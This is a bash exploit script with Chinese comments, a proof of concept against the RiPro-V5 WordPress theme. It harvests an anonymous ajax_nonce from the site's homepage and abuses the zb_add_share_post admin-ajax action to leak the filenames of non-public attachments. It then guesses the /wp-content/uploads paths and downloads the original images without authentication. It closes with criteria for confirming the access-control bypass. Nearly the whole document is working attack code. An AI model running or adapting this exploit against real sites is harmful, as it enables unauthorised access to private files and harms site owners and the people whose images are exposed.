#!/usr/bin/env bash
# RiPro-V5: 非公开附件文件名匿名泄露 -> 静态 uploads 直链匿名下载原图（只读）
# 前置: WordPress + RiPro-V5 主题；无需账号/Cookie；1~2s/请求，勿批量拖原图
# 用法:
#   bash ripro_v5_attachment_unauth_download.sh https://TARGET <ATTACHMENT_ID>
#   bash ripro_v5_attachment_unauth_download.sh https://TARGET          # 只做基线+nonce
set -u
TARGET="${1:-https://TARGET}"; TARGET="${TARGET%/}"
AID="${2:-0}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36'
C() { curl -sS --http1.1 -A "$UA" "$@"; }

echo "== [0] 匿名 nonce（首页内联 var zb）=="
NONCE=$(C "$TARGET/" | grep -oE '"ajax_nonce"\s*:\s*"[a-zA-Z0-9]+"' | head -1 | grep -oE '[a-zA-Z0-9]+"$' | tr -d '"')
[ -z "${NONCE:-}" ] && { echo "[-] 未取到 ajax_nonce：非 RiPro-V5 或首页 JS 已改版 —— 止损"; exit 1; }
echo "[+] nonce=$NONCE"

echo "== [1] 校准当前上传目录 YYYY/MM 与扩展名（取一条公开媒体做样本）=="
SAMPLE=$(C "$TARGET/wp-json/wp/v2/media?per_page=1")
echo "$SAMPLE" | head -c 300; echo
YM=$(python3 - "$SAMPLE" <<'PY' 2>/dev/null || true
import json,sys,re
m=json.loads(sys.argv[1])[0]
su=m.get("source_url") or (m.get("guid") or {}).get("rendered","")
r=re.search(r"/(\d{4})/(\d{2})/", su)
print(r.group(1)+"/"+r.group(2) if r else "")
PY
)
EXT=$(python3 - "$SAMPLE" <<'PY' 2>/dev/null || true
import json,sys
m=json.loads(sys.argv[1])[0]
print((m.get("source_url") or "").rsplit(".",1)[-1].lower())
PY
)
YM="${YM:-$(date +%Y/%m)}"; EXT="${EXT:-jpg}"
echo "[+] 试目录 YM=$YM  样本扩展名=$EXT"

[ "$AID" = "0" ] && { echo "[*] 未给附件 ID，仅完成基线；用法见脚本头"; exit 0; }

echo "== [2] 读 title（=文件名主干）+ 确认对象是附件 =="
RESP=$(C -X POST "$TARGET/wp-admin/admin-ajax.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "action=zb_add_share_post&nonce=${NONCE}&post_id=${AID}")
echo "$RESP" | head -c 600; echo
NAME=$(printf '%s' "$RESP" | python3 -c 'import json,sys;print(json.load(sys.stdin)["msg"]["data"]["title"])' 2>/dev/null || true)
URLF=$(printf '%s' "$RESP" | python3 -c 'import json,sys;print(json.load(sys.stdin)["msg"]["data"]["url"])' 2>/dev/null || true)
[ -z "${NAME:-}" ] && { echo "[-] title 为空：ID 不存在/非附件，换 ID —— 止损"; exit 1; }
echo "[+] 文件名主干 title=$NAME"
case "$URLF" in *"?attachment_id=${AID}"*) echo "[+] url 字段确认：该 ID 是附件（post_type=attachment）";; *) echo "[!] url 不含 ?attachment_id=${AID}：可能不是附件对象，结论需谨慎";; esac

echo "== [3] 对照：REST media 与附件页（证明匿名本不应可见）=="
C -w '\n    REST media HTTP %{http_code}\n' "$TARGET/wp-json/wp/v2/media/${AID}" | head -c 300; echo
C -o /dev/null -w '    attachment page HTTP %{http_code}\n' "$TARGET/?attachment_id=${AID}"

echo "== [4] 静态直链（两命名空间 × 常见扩展名, 同一文件名主干）=="
HIT=0
for E in "${EXT}" jpg jpeg png webp gif; do
  for P in "/wp-content/uploads" "/home/$(echo "$URLF" >/dev/null; echo user)"; do
    U="$TARGET$P/$YM/$NAME.$E"
    OUT=$(C -o /tmp/f_$$ -w '%{http_code} %{content_type} %{size_download}' "$U" || true)
    case "$OUT" in
      200*image/*)
        echo "[+] HIT $U -> $OUT"; file /tmp/f_$$; HIT=1; cp /tmp/f_$$ "./f${AID}.bin" ;;
    esac
  done
done
rm -f /tmp/f_$$
[ "$HIT" = "0" ] && echo "[-] 未命中：换 YM / 扩展名；若整站 /uploads 都 403/404 则站点做了目录 deny，本条不成立"

echo "== 判据 =="
cat <<'TXT'
成立需三条同时满足：
 a) admin-ajax 返回 status:1 且 title 非空，url 指向 ?attachment_id=<ID>
 b) GET /wp-json/wp/v2/media/<ID> 为 401 rest_forbidden（或附件页 404）——对象对匿名不可见
 c) 按 title + YYYY/MM + 扩展名 拼出的静态直链返回 200 + image/*，file 确认为真实图片
只要 c) 成立，就说明 REST/页面两层访问控制在静态 uploads 上失效，私有/未公开对象的附件原图可匿名下载。
TXT
